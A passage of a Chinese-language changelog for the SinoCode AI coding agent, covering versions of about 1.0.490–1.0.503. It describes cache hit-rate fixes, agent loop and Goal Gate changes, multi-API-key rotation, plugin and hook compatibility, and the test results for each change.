- `run_loop.rs` 每轮结束调用 `spawn_turn_digest_if_worthwhile` 重放完整前缀生成预生成摘要，但其唯一消费方 `assemble_prepared_digest_summary` 仍是 `#[cfg(test)]`，生产压缩只走 LLM 管线——实测当日 5 次调用消耗约 30 万 prompt token、约 20 万未命中，纯属成本与命中率损耗。现移除调用并在方法文档标注「恢复调用前必须先接通生产消费方」。
- 账本口径复核：仪表盘命中率按 token 加权（`cache_hit / prompt`），辅助与脚本流量当日合计仅占约 1%（排除后 77.2% vs 76.8%），76% 不是统计口径失真。

### 修复：工具调用失败与 Doom Loop 误杀（只读轮询）

- `search_files` 内容正则含 `\n`/`\r` 时，ripgrep 默认以 exit 2 拒绝；现自动启用 `--multiline`，fallback 实现同步按整段内容匹配并反算行号。
- `search_files` 的 `path` 允许直接指向已存在文件：内容搜索按该文件匹配，文件名 glob 按所在目录枚举；错误提示同步改写，不再把「文件路径」一律判为非法。
- Doom Loop 不再按连续次数硬拒合法轮询：新增输出指纹（结果内容变化）与主动间隔（≥10s）两个「有进展」信号，命中任一即清零重计，避免等构建/上传的定时轮询第 3 次被误杀。

### 输入缓存命中率审计（2026-10-23 实测 76.80%）

- 逐请求回放账本：GLM 会话 1,567 万 token（76.0%）、deepseek-官方 1,520 万（80.5%）合计占当日 97%；未命中主要集中在多段整段 0% 与「仅命中 4,096」的区间（14:39–14:52、18:57–19:27 等），同前缀请求在数分钟内命中率在 0% 与 97% 间跳变，且无模型/工具切换——属网关侧缓存未就绪或按 4K 页粒度失效，非提示词前缀抖动。
- 代码侧可归因项已修复：折叠摘要重写（上节）、死摘要调用（上节）；另有约 40 万 token 来自会话中途在 `deepseek-v4.1-flash` / `-官方` 之间切换，不同 provider 条目的缓存命名空间独立，命中率仅 5%，建议同一会话内保持同一 provider 条目。

### 验证

- `cargo test -p sinocode-core --lib context::tests`：137 通过。
- `cargo test -p sinocode-core --lib agent::`：426 通过。
- `cargo test -p sinocode-tools --lib`：Doom Loop / search_files 相关全通过（新增用例见测试文件）。

## [1.0.502] — 2026-10-23

### 新增：轮次间扩展钩子 `PrepareNextTurn`（§9-5 实施）

- 对齐 Pi `prepareNextTurn`（`agent-loop.ts:186-200`）：轮次边界（assistant + 工具结果落地后、下一次请求前）可独立改写下一轮 `model / thinking_level / context`，或 `deny` 拦截。
- `HookEvent::PrepareNextTurn`（Gate，`hooks_sandbox.rs:180-205`）：插件返回 `modified`（改写 `model`/`thinking_level`/追加动态 `context`）或 `deny`（拦截）；`thinking_level` 映射到 `extended_thinking`（`off` 禁用，`low/high/xhigh` 对应 `EffortLevel` + 预算）。
- 触发点（`run_loop.rs` 正常收尾分支 `run_loop.rs:1321-1360`）：仅当本轮经历过 `ExecutingTools` 且未 abort（`pnt_turn_pending` 在迭代顶部清零、工具成功落地时置位），首轮无工具结果时不触发——与 Pi 轮次边界语义一致。
- 优先级：`PrepareNextTurn` 先于 `PrepareRequest` 执行（轮次边界在前、请求级在后），后者仍可覆盖单次请求参数。
- 压缩仍内联在 `step_decide`，**不**挂载到 `PrepareNextTurn`（压缩策略已稳定，挂载会引入竞争机制，与 §8-1 降级 §9-1 的理由一致）。
- 测试：`part2.rs` 新增 8 条 `test_pnt_*`（无 hook_manager 放行、文本钩子透传、gate deny 拦截、model/thinking_level 改写、非法 thinking_level 忽略、历史类键忽略、非对象 patch 忽略、无钩子 manager 调用安全），全部通过；`cargo build -p sinocode-core` 零告警；`cargo clippy` 全仓清零。

### 修复：GUI 用户中断时插话/E4 队列滞留

- 用户点"停止"（`stop_inference`）时，abort 会跳过 spawn 任务尾部的队列检查，导致 E4 队列中尚未派发的消息永久滞留；且中断前已入队、但尚未被 Agent 在安全点消费的 `UserMessage` 插话会被丢弃——前端已乐观渲染气泡，但会话历史里没有，重开会话后气泡消失、下一轮模型也读不到这些指令。
- `gui/src-tauri/src/commands/chat.rs`：
  - 抽出 `emit_next_queued_message`，在正常收尾与 `stop_inference` 两个调用点共用（中断路径补派发，避免滞留）。
  - 新增 `preserve_unconsumed_steers`：中断时把 `soft_interrupt::UserMessage` 来源的未消费插话按入队顺序补进 `current_messages` + `current_events`（只写快照、不回推前端，前端插话时已乐观渲染，避免重复气泡），随后随 `stop_inference` 既有的快照落盘写入会话历史。
  - 新增 `stop_preserve_tests`（`gui/src-tauri`）验证中断保留路径。
- `gui/src/components/ChatPanel.tsx`：
  - 手动发送新消息前只清理上一轮残留的"已发送/失败"插话项，保留 `pending/sending`（尚未执行的指令不能因手动发送而丢失）。
  - 引入 `stopInFlightRef`：手工停止正在进行中（等后端 `stop_inference` 完成 abort/落盘）时，队列续跑必须等它结束，否则 `send_message` 会撞上仍持有 `send_lock` 的旧任务，被后端降级为 E4 排队且无人消费。

### 验证

- `cargo test -p sinocode-core`：2120 全通过（含新增 8 条 `test_pnt_*`）。
- `cargo test -p sinocode-plugins`：195 全通过。
- `cargo test -p sinocode-gui`：35 全通过（含新增中断保留测试）。
- `cargo clippy -p sinocode-core -p sinocode-plugins`：清零。
- `cargo build -p sinocode-gui`：通过（`.rsrc merge` 警告为既有环境产物合并问题，非本次引入）。

## [1.0.501] — 2026-10-23

### 新增：Agent 正常收尾前消费残留的 follow-up 用户插话（§9-4）

- 对齐 Pi 外层循环语义：`agent_response` 即将 `end_turn` 时调 `getFollowUpMessages()`，若队列中有用户补充消息则注入并继续本轮，而非留到下一次 run（Pi `agent-loop.ts:310-317`）。
- SinoCode 接线点在 `run_loop.rs:1398-1412`（正常收尾分支退出前）：消费 `drain_follow_up_soft_interrupts`（`run_loop.rs:97-124`，仅取 `UserMessage` 来源，避免把系统通知/工具建议混入 follow-up 语义）；命中则 `inject_soft_interrupts` + 重回主循环（`AgentState::BuildingPrompt`），非用户消息保留到下次进入。
- 复用现有 `queue_user_steer` 通道，不引入新队列结构；`agent.rs` 零改动，改动限于收尾分支 1 处 + 方法 1 处 + 日志。

### 评估：轮次间扩展钩子（§9-5，暂不实施）

- Pi `prepareNextTurn`（`agent-loop.ts:186-200`）在轮次边界独立改写 context/messages/model/thinkingLevel，压缩挂载于此。SinoCode 现状：`PrepareRequest` Gate（`hooks_sandbox.rs:19-124`）已覆盖 model/context 改写面，`FinishTurn` Observer（`hooks_sandbox.rs:152-176`）提供收尾统计。
- 真缺口：① 无轮次级（assistant+工具结果后）独立触发点；② 模型层无分档思考（`thinkingLevel` 无对应概念）；③ 压缩内联在 `step_decide` 未挂钩子。
- 结论：缺口 ② 依赖模型层另立项；缺口 ①③ 需改 `HookEvent` 枚举 + `run_loop.rs` 轮次边界 + 插件侧，且须定义与 `PrepareRequest` 的改写优先级。当前无生产需求，暂不实施，设计说明已入 `docs/pi-gap-analysis-2026-10.md` §9。

### 评估：定期调度 task graph（§9-7）与 MCP OAuth（§6）——立项挂起

- §9-7：独立新机制（task graph 视图 + per-conversation agent + extensions），与会话生命周期解耦，若实施须先定会话-任务映射模型。本轮范围外，挂起。
- §6 MCP OAuth：高风险能力缺口（OAuth 2.1 + PKCE + 动态注册 + 回调/刷新），需先确认有真实 MCP OAuth 用户需求再立项。挂起。

### 验证

- `cargo test -p sinocode-core`：全量通过（含 `test_inject_soft_interrupts_emits_user_stream_event` 等既有插话用例，无回归）。
- §9-4 接线仅触及 `run_loop.rs`，未改动 `agent.rs`，无 §12-2 巨型文件风险。

## [1.0.500] — 2026-10-23

### 修复：长任务未完成却提前结束（Goal Gate 一次性闩锁耗尽）

- 1.0.478 为治「模型复读同一份总结」把强总结门控改成了**每个用户轮次最多拦截一次**。但该闩锁在整个轮次内有效，长任务（会话轮次上限 500）里很早就会被用掉；2026-10-23 12:42 的会话实证：`todo_write` 仍留有 in_progress / pending（发布任务尚未执行），模型输出总结却被直接放行，任务提前结束。
- 改为按「拦截后是否还有新工具工作」判断：记录上次拦截时的 `tool_call_count`，之后模型若又调用了工具，说明它在继续推进而非复读，todo 未清零前允许再次拦截；只有**没有新工具调用**（纯复读）时才强制放行。四条门控（中间进度报告、强总结信号、todo 未清零、收尾不完整）统一走这套判断，1.0.478 的防复读效果保留。

### 修复：`run_subagents_parallel` 拒绝合法字段名

- 2026-10-23 12:39 的调用传入 `{"agents":"[{\"content\":…,\"intent\":…,\"subagent_type\":\"explore\"}]}"`，因别名表缺少 `content` / `intent` 被判「缺少必需参数 prompt」而整批失败。
- `content` 加入 prompt 别名，`intent` 加入 description 别名（与 `instruction/task/query/input`、`brief/title` 并列），并补回归测试。
- 缺参错误信息现在会列出实际收到的字段名，模型可据此一次改对，而不是盲猜。

### 修复：后台命令日志跨进程复用时带出陈旧输出

- 后台进程计数器在每个进程内从 1 重新开始，`.sinocode/background/bg-<id>.log` 以追加方式打开，新命令的日志会接在**上一次进程运行**的同号文件后面。模型读日志尾部时把旧报错当成当前构建结果（12:42 会话中据此误判构建环境）。
- 每次启动/转为后台时改为截断写入，并在文件头写入 `# bg-<id> started_at=<时间> cwd=<目录>` 与命令原文，保证日志只属于当前这次执行。

### 改进：session-context 信封移入动态后缀，保护输入缓存命中

- 运行态快照（环境 + 工作区 + 背景记忆）此前作为独立 user 消息插在**全部对话历史之前**：背景记忆一变就改写整段历史前缀，整轮缓存失效；即使不变，每轮剥离再插回也改变了历史结构。
- 现并入 Tier3 动态系统后缀，由各 provider 发送层（Anthropic / OpenAI / Gemini）重定位到当轮最后一条 user/tool 消息——历史消息字节保持稳定，记忆更新只影响当轮尾部。系统前缀、工具列表、历史前缀三层缓存均不再被它破坏。

### 其他

- GUI 输入框占位提示改为：`输入消息...（Enter发送，Shift+Enter换行，粘贴图像以附加，/输入命令，@触发引用补全）`（英文同步）。
- GUI 侧 larksuite SDK 的 `.proto` 编译工具改用仓库自带二进制，cargo 以 `relative=true, force=true` 解析，编译任意子 crate 都能命中，不再读取用户环境变量。
- 输入框换行键行为：Enter 发送、Shift+Enter 换行（按用户要求写入提示文案）。

### 验证

- `cargo test -p sinocode-core --lib`：2110 passed / 0 failed。
- `cargo test -p sinocode-tools --lib`：572 passed / 0 failed / 1 ignored。
- 新增用例：`test_parse_parallel_tasks_accepts_content_and_intent`（复现 12:39 原始载荷）、`test_goal_gate_reblocks_pending_todos_after_new_tool_work`（“已拦截→继续调用工具→再次拦截→无新工具才放行”的完整序列）。

## [1.0.498] — 2026-10-22

### 新增：同一提供商可配多把 API Key，429/额度耗尽时无缝轮换

提供商额度是按 key 计的：单把 key 打满就会把整个会话降级到别的提供商。现在一个提供商可以配多把凭据，语义是**顺序优先 + 出错才轮换**——平时只用第一把；它返回 429/配额类错误时**立即**换下一把（不在同一把上退避重试）；一轮走完全部仍失败，等 2 秒再探第二轮（限速常按分钟重置）；**来回两轮都失败**才放弃该提供商，交给既有的提供商级 failover。

**配置形态（读旧写旧）**

- `[api_keys]` 的值改为 untagged 枚举 `ApiKeyValues::{Single, Many}`：单把仍序列化成字符串（升级不会把任何人的 config.toml 改写成数组，也不需要迁移脚本），多把写成 `openai = ["sk-a", "sk-b"]`，数组顺序即优先级。
- 环境变量同样成池：条目上的 `api_key_env`（永远排第一把）+ 新增 `api_key_envs`（第 2..N 把）。env 与明文仍互斥，声明了 env 就清掉同名明文。
- 保存的三态语义不变：`None` = 不动已有值、`Some(非空)` = 覆盖、`Some(空)` = 清空。历史单值入口（`config set api_key.<provider>`、密钥管理那一行）改成**只替换第 1 把、保留 2..N**，否则改一次密钥就把整个轮换池压成了一把。
- ⚠️ 降级风险：`[api_keys]` 出现数组形态后，**旧版本二进制读不了**（它按 `String` 解析会失败）。回滚前需先把数组改回单字符串。

**运行期**

- 每把 key 一个独立 provider 实例（凭据烤在 `reqwest::Client` 的 default_headers 里，共享实例改头会有竞态）；`MultiKeyProvider` 对外仍是一个 `ModelProvider`，ModelRouter / AgentLoop / 子代理无感。
- 池成员把新增的 `ProviderConfig::retry_on_rate_limit` 置 false：额度耗尽型 429 用同一把 key 重试必然再失败，还要吃掉最长 3×60s 的 Retry-After，立即上抛才能把时间让给下一把。默认仍是 true，单 key 行为一字不变。
- 坏 key 只冷却自己（配额类 30s 起按 2 的幂翻倍、凭据类 600s，上限 600s），状态放实例内的 `Arc<Mutex<..>>`（克隆出的子路由器共享同一份），**不塞进 `provider_health` 全局注册表** —— 否则按提供商列举的诊断与 UI 会出现 `名字#key2` 这类幽灵条目。
- 全池耗尽时的错误文案保留 `429` token，于是现有 `classify_failover_error_message` 照旧把该提供商标记不可用 —— 提供商级 failover 零改动。
- 一期范围：OpenAI 兼容全家桶 + Anthropic。文心/Bedrock 的凭据是 key+secret 成对（同一 secret 配不同 key 是错的，文心的 OAuth token 缓存一个提供商也只有一个槽位）、Gemini 的 key 走 URL query、ollama/lmstudio 无凭据，均明确不进池（`provider_type_supports_key_pool` 把关）。
- 三条 provider 构造路径（core `create_provider_from_entry`、GUI `rebuild_router`、GUI `test_connection`）统一调 `with_key_pool`，避免「GUI 里配了多把、实际只有第一把生效」这类同配置不同行为。

**GUI**：提供商编辑对话框在原「API Key / 环境变量」行下方追加第 2..N 把（逐行显示/隐藏、移除、再加一把；env 行逐个检查变量是否存在，未设置时提示「换到它时仍会失败」）。旧的「API 密钥管理」每行仍是一个提供商，编辑的是首把并显示 `×N` 计数与说明，整池增删去提供商卡片的「编辑」。新组件拆到 `ProviderKeyPool.tsx`（Settings.tsx 已 5200+ 行，受源码体积棘轮约束）。「测试连接」也走池 —— 第一把已超额的提供商仍应测通，否则界面会误报连接失败。

**CLI**：`provider add --key-source plaintext --api-key-stdin` 每行一把 key；`--api-key-envs A,B`（可重复/逗号分隔）；`config set api_keys.<provider> k1,k2`；`provider show` 报出「共 N 把可轮换」（只显掩码）；`provider test` 复用 `create_provider_from_entry`，测的就是轮换后的池。

**安全**：修复 `sinocode-server` 的 `GET /api/config` —— 它此前只掩码字符串值，`[api_keys]` 支持数组后会把明文 key 池整份外泄，现在逐元素掩码。日志与错误文案只出现 `API Key #N` 这类标签，不含 key 内容。

### 顺带随本版发布（此前未提交的在途改动）

- 插件技能声明路径：按清单里的相对路径（`./skills/engineering/tdd`）解析为插件目录内绝对路径，并校验结果仍在插件目录内 —— `../` 越界与绝对路径一律拒绝；同时递归收集含 `SKILL.md` 的目录（最多 3 层，跳过符号链接/`.git`/`node_modules`），兼容 `skills/<技能>` 与 `skills/<分类>/<技能>` 两种布局。
- `plugin.json` 的 `author` 兼容两种写法：官方包（mattpocock/skills 等）用的是对象形态 `{name,url}`，此前硬声明成 `Option<String>` 会让整个包解析失败、被误判为「非插件包」，安装目录名连带降级成仓库名。改为 untagged 枚举 `PluginAuthor::{Name,Object}`。
- CLI 退出前暂停（双击 exe 防闪退）改为**仅在 stdin 确是终端时**暂停：Windows 分支原来无条件 `read`，脚本化/管道调用会永久挂死。
- GUI 中断总结文案与呈现：中断轮不再显示「⚠️ 中断」标题，只留一行「用户已主动终止」，减少多余输出。
- 上述在途改动顺带清掉一处 `sinocode-plugins` 测试里的 `clippy::needless_borrow`，使 `cargo clippy --workspace --all-targets -- -D warnings` 重新归零。

### 验证

- `cargo test --workspace`：3531 passed / 0 failed / 19 ignored（较上版 +21，含本功能新增用例）。
- `cargo clippy --workspace --all-targets --no-deps -- -D warnings`：通过，无需豁免（本次把在途改动里 `sinocode-plugins/src/compat.rs` 的一处 `needless_borrow` 一并清掉了）。
- `crates/sinocode-models/tests/multi_key_rotation.rs`：**真 HTTP 打靶**（进程内 `TcpListener` 假装 OpenAI 端点，第一把恒 429、第二把返回正常补全）两条硬性诉求各一条：
  - 第一把 429 后**恰好两次请求**（`Bearer key-1` → `Bearer key-2`），证明没有在同一把 key 上退避重试；
  - 全池 4 次尝试（2 把 × 2 轮）后放弃，且错误判定为 `should_mark_unavailable()` —— 换提供商的时机正是「来回 2 轮全错」。
- CLI 端到端（本地 mock + 真实 `sinocode.exe`）：`provider add` 一次喂两把 → 配置里落盘成数组 → `provider show` 报「共 2 把可轮换」 → `provider test` 6 ms 内由第二把跑通，mock 侧收到的 Authorization 顺序为 `demo-key-1` → `demo-key-2`。
- GUI：`npm test`（vitest）370 passed / 1 skipped，`npx tsc --noEmit` 与 `npm run build` 通过；新增 `ProviderKeyPool.test.tsx` 覆盖编号、单行编辑隔离、删行保序、掩码切换、env 未设置告警，以及对话框凭据池的三态语义（env 名池始终下发含空数组，明文池空时传 null 不动已有 key）。
- `scripts/check-file-sizes.ps1`：448 个文件通过（8 个预警均低于 6000 行上限，Settings.tsx 5256 行）。
- 未能做：浏览器级 UI 实测。`gui/e2e/smoke.spec.ts`（Playwright）在本机四个用例全部挂在既有的 mock-tauri 缺陷上（页面快照为「应用发生错误」/ `Cannot read properties of undefined (reading 'currentWindow')`），与本功能无关，但意味着界面上只做到了类型检查与单测。

## [1.0.497] — 2026-10-22

### 修复：显式配置的同名共享模型被启动清洗误删

现象：在「自建分组」中同时添加 `z-ai/glm-5.3-flash` 与 `deepseek-v4.1-flash` 后，聊天框模型下拉框只剩前者；重启后 `~/.sinocode/config.toml` 中 `自建分组.available_models` 也只剩 `z-ai/glm-5.3-flash`。

根因：`SinoCodeConfig::load()` 的迁移清洗 `sanitize_auto_select_markers()` 包含「跨提供商模型污染」清理，会删除每个提供商 `available_models` 中「等于其他提供商默认模型」的条目。`deepseek-v4.1-flash` 同时是 `DeepSeekFlash专0.21` 等提供商的默认模型，因此被误删；`z-ai/glm-5.3-flash` 是「自建分组」自身默认模型，恰好保留。v1.0.486 起同名模型跨提供商已是合法配置（下拉框按「模型名 + 提供商」联合标识），该清理与新能力冲突。

修复：移除跨提供商删除逻辑——`available_models` 是用户显式配置，加载时只过滤内部标记与空值，不再按默认模型归属裁剪。新增按真实配置构造的回归测试。注意：已被删除的条目无法自动恢复，升级后需在「自建分组」中重新添加一次。

### 新增：GitHub 集合仓库批量安装技能

- CLI：`sinocode plugin install <git-url> --git --all` 一次性安装仓库内全部含 `SKILL.md` 的技能；交互命令 `/plugin install ... --all` 同步支持。
- GitHub 页面 URL 直接安装：`.../tree/<branch>/<path>` 自动定位子目录安装单个技能，`.../blob/...` 取其父目录；`git@github.com:` 形态归一化为 HTTPS。非 GitHub 地址保持原行为。
- GUI 后端 `install_skill_from_git` 增加可选 `all` 参数，返回实际安装的技能数量与名称列表；已存在的技能目录自动跳过。
- 新增 9 个 GitHub URL 解析单测（裸仓库、`.git`、tree/blob 子路径、仅分支、scp 语法、非 GitHub 地址等）。

### 验证

- `cargo test --workspace`：3510 passed / 0 failed / 19 ignored。
- `cargo clippy --workspace --all-targets --no-deps -- -D warnings`：通过，无豁免。
- GUI：`npm test` 359 passed / 1 skipped；`npx tsc --noEmit` 与 `npm run build` 通过。
- `scripts/check-file-sizes.ps1`：448 个文件通过（8 个预警均低于 6000 行上限）。
- 顺带清理 v1.0.492 遗留的两处测试断言（延迟池迁移后的工具计数、被 rustfmt 改坏语义的 `edit_file` 空串删除用例）与一批存量 clippy 告警（doc comment 空行/缩进、冗余 cast、复杂类型别名），均不改变运行时行为。

## [1.0.496] — 2026-10-21

### Magpie 本地网关作为一等公民 provider 接入

- 新增 `sinocode-core::magpie`：只读 `~/.config/magpie/settings.json` 的 `port`，通过 `GET /api/hello` 校验对端身份，`GET /v1/models` 拉取模型目录；对 loopback 请求显式 `no_proxy`，代理环境下不受影响。
- 设置页新增 Magpie 卡片：检测状态与重新检测、一键接入（新增 `magpie` provider 并设为默认）、断开并精确恢复接入前的默认 provider/model、刷新模型（保留当前选择）、切换默认模型；卡片内附完整中文使用说明与排障指引。
- 接入为加法式：不替换、不删除任何既有 provider；若已存在同名但非本机端点的 `magpie` 条目则拒绝覆盖，避免误改用户配置。
- CLI 新增 `sinocode provider magpie status|on|off|models`，会话内 `/provider magpie ...` 同步支持。

### 验证
- `cargo test -p sinocode-core --lib`：2094 passed，0 failed；`cargo test -p sinocode-cli`：58 passed，0 failed；`tsc --noEmit` 与 GUI `cargo check` 通过。
- 与本机 Magpie 0.1.1296 实测：检测成功、拉取 32 个模型、刷新保留选择、断开后默认 provider/model 精确恢复。

## [1.0.495] — 2026-10-21

### 插件面板按包折叠（R-FIX-2026-10-21）

已安装主视图由「平铺每个技能/Hook/命令/子代理」改为「按插件包折叠，1 条/包」：

- **后端**：`sinocode-plugins` 新增 `PluginPackageBrief` 与 `list_installed_package_briefs()`，扫描 `plugins/` 下已安装且未禁用的包，读取 `.claude-plugin/plugin.json` 的 name/description/version；新增 Tauri 命令 `list_installed_packages`，返回包级 `PluginInfo`（category 固定 `package`、含 enabled 状态）。
- **前端**：`usePlugins` 新增 `installedPackages` 状态与 `loadInstalledPackages()`，安装/卸载/市场/Git 各路径均刷新包清单；`PluginManager` 的「已安装」主视图改走包级条目（1 条/包），包内部组件不再平铺；包条目隐藏「卸载」按钮（卸载针对具体组件而非包名）；新增 `package` 分类配色。
- 包内技能/Hook/命令/子代理仍由 `list_plugins` 平铺，供输入框 @技能 补全等场景使用。

### Magpie 本地网关代码随版本入库

本次发布同时包含了 Magpie 本地网关的初步代码（`sinocode-core::magpie`、GUI 设置页 Magpie 卡片、CLI `provider magpie` 子命令、Tauri `magpie` 命令），但功能尚未完整，完整说明与验证见 [1.0.496]。

### 验证
- `cargo check -p sinocode-plugins` / `cargo test -p sinocode-plugins` / `tsc --noEmit` 均通过。

## [1.0.494] — 2026-10-21

### 修复长任务误切模型、任务提前结束、工具/子代理参数容错

#### 1｜长编译期间正常工具调用不再触发模型切换
- `no_content_wall_clock_timeout_secs` 语义改为「既无正文、也无有效工具产出」：正文输出、工具成功执行、后台任务进度都会刷新基准；前台长工具阻塞时长继续从墙钟中扣除。
- 等待类工具（`read_tool_result` 等）的重复轮询不再计入「病态循环 / 只读空转」计数；有后台任务在飞时暂停行为性停滞判定，长编译/长批次等待不再被误切模型。
- 保留真实兜底：模型只思考不动作、连接卡死、工具连续失败且无任何进展时，仍会切换备用模型或止损。
- 新增模型侧连通性故障识别（连接被拒/重置、DNS 失败、502/503/504、请求超时）：与 401/429 同级直接切换备用模型，不再空转重试。
- 涉及文件：`agent/run_loop.rs`、`agent/mod.rs`、`agent/construct.rs`、`agent/task_completion.rs`、`config.rs`、`gui/src/components/Settings.tsx`。

#### 2｜修复「任务未完成就结束」的三条逃逸路径
- **续写轮次首迭代不再无条件放行**：用户发「继续」后 `iteration` 从 0 重新计数，旧规则直接跳过 Goal Gate；现改为只有「会话尚未产生任何工具结果」时才跳过（2026-10-21 16:56 会话实证）。
- **todo 未清零的散文式收尾也会被拦截**：原先 todo 检查只在强总结标签分支生效，长度 ≥50 字符的普通文字可经 `has_summary_body` 放行；现对所有已执行任务的收尾统一检查 pending/in_progress。
- **新增收尾不完整检测**：结尾停在冒号/逗号等悬空符号（输出疑似被截断），或以「继续/接下来/下一步…」开头的前向计划，均注入续写提示（2026-10-21 16:49/16:56 会话实证）。
- 三条新规则与既有的「中间进度报告」检测共享同一预算：每个用户轮次最多拦截一次，避免模型反复复读。

#### 3｜工具与子代理参数容错（14:51 会话实测）
- `run_subagents_parallel` 支持 `agents` 参数键、字符串化 JSON 数组，以及 `instruction`/`brief`/`name`/`subagent_type` 字段别名，修复弱模型连续两次调用失败。
- `write_file` 缺 `content` 时兼容 `new_str`/`new_string`/`text`/`body`/`value`（模型沿用 `edit_file` 字段导致 `"content" is a required property`），归一发生在 schema 校验之前。
- `search_tools` 无命中提示补充「内置工具无需检索，直接调用即可」。

#### 4｜Claude Code 插件 Hooks 兼容（claude-security）
- 支持嵌套 hooks 格式（`{"Event":[{"matcher","hooks":[...]}]}`）与条目级 `if`/`async`/`asyncRewake`；拆分 `async` 与 `asyncRewake` 字段，规避 serde duplicate field 导致整条 hook 被丢弃。
- matcher 支持 Claude 工具名别名（Bash→run_command、Read→read_file、Edit→edit_file、Task→run_subagents_parallel 等）；`if` 条件按 `ToolName(glob)` 求值。

### 验证
- `cargo test -p sinocode-core --lib`：2075 passed，0 failed。
- `cargo test -p sinocode-tools --lib`：572 passed，0 failed，1 ignored。
- `cargo test -p sinocode-plugins --lib`：182 passed，0 failed。
- 新增回归测试：等待类工具判定、模型连通性错误分类、Goal Gate 三类提前终止、`write_file` 别名归一、真实 claude-security 嵌套 hooks 解析。

## [1.0.493] — 2026-10-21

### 合并同事代码变更并补齐版本说明
- 纳入新增的 GUI 外部退出码看门狗（`crates/sinocode-watchdog` sidecar）与实时历史镜像相关改动。
- 补充 1.0.492 与 1.0.493 的 CHANGELOG，避免 Gitee release 正文使用兜底值。

## [1.0.492] — 2026-10-21

### 新增 GUI 外部退出码看门狗（sidecar）与实时历史镜像

#### 1｜新增 sinocode-watchdog crate
新增 `crates/sinocode-watchdog`（sidecar，随安装包分发），在 GUI 启动时被拉起，持有 GUI 进程句柄并阻塞等待；GUI 消失后把系统给出的退出码追加进 crash.log，用于覆盖 RaiseFailFastException、外部 TerminateProcess、Job 整体终止等进程内无法落盘的死法。

- `gui/src-tauri/tauri.conf.json`：`beforeBuildCommand` 改为先跑 `npm run build:watchdog`（新增 `gui/scripts/build-watchdog.mjs`，构建后把 exe 拷入 `gui/src-tauri/watchdog/`），`bundle.resources` 增加 `watchdog/sinocode-watchdog.exe -> resources/bin/sinocode-watchdog.exe`。
- `.gitignore` 忽略 `gui/src-tauri/watchdog/`（cargo 产物，不进 git）。
- `gui/src-tauri/src/crash_log.rs` 新增 `spawn_exit_watchdog()`（launch 早期调用，找不到 exe 时降级记录不影响启动）与 `find_exit_watchdog()`（环境变量覆盖 → 同级目录 → 向上 4 层 resources/bin）。

#### 2｜AgentLoop 实时历史镜像（解决“继续”时不记得前面任务）
- `construct.rs` / `mod.rs`：新增 `messages_mirror` 字段与 `install_messages_mirror()` / `sync_messages_mirror()`——宿主（GUI/CLI）每次 `run()` 前安装镜像，Agent 每轮构建 Prompt 前非阻塞同步 `messages`，用户插话/停止（abort）时宿主能取到本轮已产生的工具调用与结果并回填会话历史，而不是把整轮工作丢掉。
- `run_loop.rs` 的 `continue_goal_directive()` 语义重写：旧实现只要历史里出现「任务完成/总结」就禁止工具调用、让模型复述总结；新实现携带真正目标任务，语义定为「上一轮没真正达到要求，请继续推进」，并保留「只补未完成部分、不从头重跑」的护栏（曾导致 800+ 次冗余工具调用的问题）。
- GUI 侧 `state.rs` / `persistence.rs`：新增 `agent_messages_mirror` 槽位与 `restore_history_from_mirror` / `discard_messages_mirror` / `clear_messages_mirror`（正常结束清空、切会话/新建/回退/切项目/手动压缩时丢弃），附带 3 个单测覆盖回填/保留/句柄归属竞争。
- 配套命令层改动：`commands/session.rs`、`commands/chat.rs`、`commands/changes.rs`、`commands/config.rs` 接入镜像回填与清理。

### 验证
- `cargo build -p sinocode-watchdog --release --target x86_64-pc-windows-gnu` 通过，3 个单测（含真实等待子进程退出码落盘）全部通过。
- `gui/src-tauri` 全量构建（tauri build + NSIS）通过，产出 `SinoCode_1.0.492_x64-setup.exe`（16.2 MB，含 watchdog sidecar）。

## [1.0.491] — 2026-10-20

### 输入缓存命中率审计与修复（4 项）

#### 1｜Anthropic 1h TTL 缺少 beta 头（关键缺陷）
`cache_ttl: "1h"` 请求会被 Anthropic API 返回 400——1h TTL 必须携带
`anthropic-beta: extended-cache-ttl-2025-04-11` 头。当前实现缺这一步，
按项目既有的 `stream_options` 自动降级模式补上：新增 beta 头常量、TTL 剥离
辅助函数，在 `chat()` / `chat_stream()` 中 400 时降级为 5min TTL 重试。

#### 2｜缓存命中率观测分母口径错误（核心缺陷）
Anthropic 协议下 `prompt_tokens` = `input_tokens`（**不含** cache_read /
cache_creation 三块），直接用 `prompt_tokens` 做分母会让命中率被系统性
算低。OpenAI 协议下 `prompt_tokens` 已含缓存命中，直接做分母是对的。
三处 `observe_cache_usage` 调用点（`step_infer.rs` ×2、`run_single.rs` ×1）
全部改用 `u.billable_input_tokens(self.provider.provider_type())`，
协议感知取正确分母。

#### 3｜缓存冷启动骤降误报
首轮 / 压缩重建后首次写缓存时 `cache_read=0`、`cache_creation` 占主导，
命中率骤降到 0 是「正在建缓存」而非「前缀断裂」，原逻辑会误报 harness bust。
新增 `cold_start` 判定（`hit_tokens==0 && cache_creation*2 >= total`），
命中时走 debug 日志而非 warn。

#### 4｜多 Agent / 子代理并行时命中率观测交叉污染
`observe_cache_usage` 的观测状态从全局单例改为 `HashMap<String,
CacheUsageObservation>` 按 scope（session_id）隔离，三处调用点全部传入
`session_id`；`static` 初始化改用 `LazyLock`（`HashMap::new()` 在 static
中不可用）。同时补齐了 `cache_creation_tokens` 参数签名。

#### 5｜Anthropic 流式路径 cache_read 依赖 message_start 事件
两处兜底 debug 日志，覆盖不同失败模式，便于排查协议变更或 SSE 事件缺失
导致的缓存统计静默归零：
- `message_delta` 分支 `input_tokens == 0`：正常流中 message_start 一定先于
  message_delta，若到 message_delta 时 input_tokens 仍为 0，提示事件缺失；
- `message_start` 分支 usage 对象整体缺失（`usage == null`）且
  cache_creation > 0：提示协议字段未落位（`msg["usage"]` 非对象时
  `token_u32` 返回 0，cache_read/creation 静默归零）。

## [1.0.490] — 2026-10-19

### 连接测试（test_connection）改为流式探活：首块即判连通，慢思考模型不再误报超时

现象：GUI 提供商配置里点「测试连接」，对思考型模型（DeepSeek-R1 / Qwen thinking /
Claude extended thinking）常报「连接测试超时（15 秒）」，但该模型实际完全可用。

#### 1｜原因与修复

`gui/src-tauri/src/commands/config.rs` 的 `test_connection` 旧实现走非流式
`provider.chat()` + 15 秒外层超时——必须等**整轮**生成结束才返回。思考型模型在吐出
"OK" 之前会先生成大量思考 token，叠加国内网关冷启动与 TLS 握手重试，整轮极易超 15 秒，
于是「能连通但被误判为超时」。

改为**流式探活**（`provider.chat_stream()`，请求 `stream: true`、`max_tokens: 16`）：

- **判据从「整轮结束」改为「收到首个流式数据块」**——首块一到即确认端点可达且鉴权通过，
